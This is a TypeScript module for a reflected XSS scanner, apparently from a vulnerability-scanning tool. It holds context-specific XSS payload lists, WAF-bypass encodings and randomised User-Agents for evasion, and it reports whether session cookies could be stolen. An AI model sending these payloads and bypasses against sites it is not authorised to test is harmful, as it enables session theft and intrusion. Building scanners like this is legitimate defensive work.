/**
 * reflectedXSS.ts — Reflected XSS Scanner
 *
 * Tuzatilgan:
 *  - PROBE_MARKER endi statik emas — har run() da generateProbeMarker() bilan yangilanadi
 *  - User-Agent endi getRandomUserAgent() — har so'rovda boshqa brauzer
 *  - form to'ldirish realisticFieldValue() bilan
 *  - probeContext() funksiyasi probeMarker parametr qabul qiladi
 */

import axios from "axios";
import { getXssConfirmer } from "./xssConfirmer";
import { DiscoveredPage } from "../../discovery/crawler";
import { CreateVulnerabilityInput } from "../../../db/models/vulnerability";
import { Scanner } from "../scannerRegistry";
import {
  generateProbeMarker,
  getRandomUserAgent,
  realisticFieldValue,
} from "../scannerUtils";

// ── Context detection ─────────────────────────────────────────────────────────
type ReflectionContext =
  | "html"
  | "attribute"
  | "js_string"
  | "js_block"
  | "url"
  | "template"
  | "unknown";

function detectContext(body: string, marker: string): ReflectionContext {
  const idx = body.indexOf(marker);
  if (idx === -1) return "unknown";

  const before = body.slice(Math.max(0, idx - 200), idx);

  const scriptOpenIdx = before.lastIndexOf("<script");
  const scriptCloseIdx = before.lastIndexOf("</script");
  if (scriptOpenIdx > scriptCloseIdx) {
    const inDblQuote =
      (before.slice(scriptOpenIdx).match(/"/g)?.length ?? 0) % 2 === 1;
    const inSglQuote =
      (before.slice(scriptOpenIdx).match(/'/g)?.length ?? 0) % 2 === 1;
    return inDblQuote || inSglQuote ? "js_string" : "js_block";
  }

  if (/(?:href|src|action|formaction|data)\s*=\s*["'][^"']*$/.test(before))
    return "url";
  if (/\s[\w-]+=["'][^"']*$/.test(before)) return "attribute";
  if (/\{\{[^}]*$/.test(before) || /\$\{[^}]*$/.test(before)) return "template";

  return "html";
}

// ── Payload builder — marker har run() da yangi ───────────────────────────────
function buildPayloadsByContext(
  marker: string,
): Record<ReflectionContext, [string, string][]> {
  return {
    html: [
      [`<scRiPt>${marker}()</scRiPt>`, marker + "()"],
      [`<svg onload=${marker}()>`, marker + "()"],
      [`<img src=x onerror=${marker}()>`, marker + "()"],
      [`<details open ontoggle=${marker}()>`, marker + "()"],
      [`<video src onerror=${marker}()>`, marker + "()"],
    ],
    attribute: [
      [`"><scRiPt>${marker}()</scRiPt>`, marker + "()"],
      [`" onmouseover="${marker}()`, marker + "()"],
      [`' onmouseover='${marker}()`, marker + "()"],
      [`"><svg/onload=${marker}()>`, marker + "()"],
    ],
    js_string: [
      [`";${marker}()//`, marker + "()"],
      [`';${marker}()//`, marker + "()"],
      [`\`;${marker}()//`, marker + "()"],
      [`\\";${marker}()//`, marker + "()"],
    ],
    js_block: [
      [`;${marker}()//`, marker + "()"],
      [`}${marker}(){`, marker + "(){"],
    ],
    url: [
      [`javascript:${marker}()`, marker + "()"],
      [`JaVaScRiPt:${marker}()`, marker + "()"],
      [`data:text/html,<script>${marker}()</script>`, marker + "()"],
    ],
    template: [
      [`{{${marker}()}}`, marker + "()"],
      [`\${${marker}()}`, marker + "()"],
      [`<%= ${marker}() %>`, marker + "()"],
      [`#{${marker}()}`, marker + "()"],
    ],
    unknown: [
      [`<scRiPt>${marker}()</scRiPt>`, marker + "()"],
      [`"><svg onload=${marker}()>`, marker + "()"],
    ],
  };
}

// WAF bypass variants
const WAF_BYPASS_VARIANTS = [
  (p: string) => p.replace(/</g, "%3C").replace(/>/g, "%3E"),
  (p: string) => p.replace(/script/gi, "ScRiPt"),
  (p: string) => p.replace("<", "&#60;"),
  (p: string) => p.replace(/alert/g, "\\u0061lert"),
];

function isReflectedUnescaped(body: string, marker: string): boolean {
  if (!body.includes(marker)) return false;
  const idx = body.indexOf(marker);
  const ctx = body.slice(Math.max(0, idx - 30), idx + marker.length + 30);
  if (ctx.includes("&lt;") || ctx.includes("&gt;") || ctx.includes("&#"))
    return false;
  return true;
}

// ── Probe: marker yuborib context aniqlash ────────────────────────────────────
async function probeContext(
  url: string,
  paramName: string,
  isGet: boolean,
  probeMarker: string,
  extraParams?: Record<string, string>,
): Promise<ReflectionContext | null> {
  const probeValue = `PROBE${probeMarker}END`;
  try {
    let body: string;
    const ua = getRandomUserAgent();
    if (isGet) {
      const u = new URL(url);
      u.searchParams.set(paramName, probeValue);
      const res = await axios.get(u.toString(), {
        timeout: 8_000,
        validateStatus: () => true,
        headers: { "User-Agent": ua },
      });
      body = String(res.data ?? "");
    } else {
      const data = { ...extraParams, [paramName]: probeValue };
      const res = await axios.post(url, new URLSearchParams(data).toString(), {
        timeout: 8_000,
        validateStatus: () => true,
        headers: {
          "Content-Type": "application/x-www-form-urlencoded",
          "User-Agent": ua,
        },
      });
      body = String(res.data ?? "");
    }
    if (!body.includes(probeValue)) return null;
    return detectContext(body, probeValue);
  } catch {
    return null;
  }
}

export const reflectedXssScanner: Scanner = {
  name: "reflected-xss",

  async run(
    page: DiscoveredPage,
    authConfig?: Record<string, any>,
  ): Promise<CreateVulnerabilityInput[]> {
    const findings: CreateVulnerabilityInput[] = [];
    const confirmed = new Set<string>();

    // Har run() uchun unikal marker — WAF bloklolmaydi, parallel scan aralashmaydi
    const PROBE_MARKER = generateProbeMarker();
    const PAYLOADS_BY_CONTEXT = buildPayloadsByContext(PROBE_MARKER);

    // ── 1. URL parameters ────────────────────────────────────────────────────
    for (const param of page.params) {
      if (param.source !== "query") continue;
      if (confirmed.has(`p:${param.name}`)) continue;

      const context = await probeContext(
        page.url,
        param.name,
        true,
        PROBE_MARKER,
      );
      if (!context) continue;

      const payloads =
        PAYLOADS_BY_CONTEXT[context] ?? PAYLOADS_BY_CONTEXT.unknown;

      for (const [payload, marker] of payloads) {
        try {
          const u = new URL(page.url);
          u.searchParams.set(param.name, payload);
          const res = await axios.get(u.toString(), {
            timeout: 8_000,
            validateStatus: () => true,
            headers: { "User-Agent": getRandomUserAgent() },
          });
          const body = String(res.data ?? "");

          if (isReflectedUnescaped(body, marker)) {
            confirmed.add(`p:${param.name}`);

            let playwrightConfirmed = false;
            let cookieStolen: string | null = null;
            const shouldConfirm = context !== "unknown";
            try {
              const scanId = authConfig?.["scanId"] as string | undefined;
              if (scanId && shouldConfirm) {
                const confirmer = await getXssConfirmer(scanId);
                if (confirmer.isAvailable()) {
                  const confirmUrl = confirmer.buildConfirmUrl(
                    page.url,
                    param.name,
                    context,
                    PROBE_MARKER,
                  );
                  const result = await confirmer.confirm(
                    confirmUrl,
                    PROBE_MARKER,
                    context,
                  );
                  playwrightConfirmed = result.confirmed;
                  cookieStolen = result.cookieValue;
                }
              }
            } catch {
              /* confirmation failed — still report */
            }

            findings.push({
              scanId: "",
              type: "xss",
              severity: playwrightConfirmed ? "critical" : "high",
              title: playwrightConfirmed
                ? `CONFIRMED XSS in "${param.name}" — cookie: ${cookieStolen ? "STOLEN" : "accessible"}`
                : `Reflected XSS in URL parameter "${param.name}" (${context} context)`,
              rawEvidence: {
                url: u.toString(),
                parameter: param.name,
                payload,
                context,
                detectionMethod: "context-aware",
                playwrightConfirmed,
                cookieStolen: cookieStolen ? "[REDACTED - exists]" : null,
              },
              cvssScore: playwrightConfirmed
                ? 9.3
                : context === "js_string" || context === "js_block"
                  ? 8.5
                  : 7.4,
              cweId: "CWE-79",
            });
            break;
          }
        } catch {
          /* skip */
        }
      }

      // WAF bypass
      if (!confirmed.has(`p:${param.name}`)) {
        const [basePayload, baseMarker] = payloads[0];
        for (const bypass of WAF_BYPASS_VARIANTS) {
          try {
            const u = new URL(page.url);
            u.searchParams.set(param.name, bypass(basePayload));
            const res = await axios.get(u.toString(), {
              timeout: 8_000,
              validateStatus: () => true,
              headers: { "User-Agent": getRandomUserAgent() },
            });
            const body = String(res.data ?? "");
            if (isReflectedUnescaped(body, baseMarker)) {
              confirmed.add(`p:${param.name}`);
              findings.push({
                scanId: "",
                type: "xss",
                severity: "high",
                title: `Reflected XSS in "${param.name}" (WAF bypass, ${context} context)`,
                rawEvidence: {
                  url: u.toString(),
                  parameter: param.name,
                  payload: bypass(basePayload),
                  context,
                  detectionMethod: "waf-bypass",
                },
                cvssScore: 8.0,
                cweId: "CWE-79",
              });
              break;
            }
          } catch {
            /* skip */
          }
        }
      }
    }

    // ── 2. Form inputs ───────────────────────────────────────────────────────
    for (const form of page.forms) {
      for (const input of form.inputs) {
        if (
          ["password", "hidden", "file", "submit", "button", "image"].includes(
            input.type,
          )
        )
          continue;
        const key = `f:${form.action}:${input.name}`;
        if (confirmed.has(key)) continue;

        const extraParams: Record<string, string> = {};
        form.inputs.forEach((i) => {
          extraParams[i.name] = realisticFieldValue(i.name, i.type);
        });

        const context = await probeContext(
          form.action,
          input.name,
          form.method === "GET",
          PROBE_MARKER,
          form.method !== "GET" ? extraParams : undefined,
        );
        if (!context) continue;

        const payloads =
          PAYLOADS_BY_CONTEXT[context] ?? PAYLOADS_BY_CONTEXT.unknown;

        for (const [payload, marker] of payloads.slice(0, 3)) {
          try {
            const data = { ...extraParams, [input.name]: payload };
            let body: string;

            if (form.method === "GET") {
              const u = new URL(form.action);
              Object.entries(data).forEach(([k, v]) =>
                u.searchParams.set(k, v),
              );
              const res = await axios.get(u.toString(), {
                timeout: 8_000,
                validateStatus: () => true,
                headers: { "User-Agent": getRandomUserAgent() },
              });
              body = String(res.data ?? "");
            } else {
              const res = await axios.post(
                form.action,
                new URLSearchParams(data).toString(),
                {
                  timeout: 8_000,
                  validateStatus: () => true,
                  headers: {
                    "Content-Type": "application/x-www-form-urlencoded",
                    "User-Agent": getRandomUserAgent(),
                  },
                },
              );
              body = String(res.data ?? "");
            }

            if (isReflectedUnescaped(body, marker)) {
              confirmed.add(key);
              findings.push({
                scanId: "",
                type: "xss",
                severity: "high",
                title: `Reflected XSS in form field "${input.name}" (${context} context)`,
                rawEvidence: {
                  formAction: form.action,
                  formMethod: form.method,
                  parameter: input.name,
                  payload,
                  context,
                  detectionMethod: "context-aware",
                },
                cvssScore: 7.4,
                cweId: "CWE-79",
              });
              break;
            }
          } catch {
            /* skip */
          }
        }
      }
    }

    return findings;
  },
};
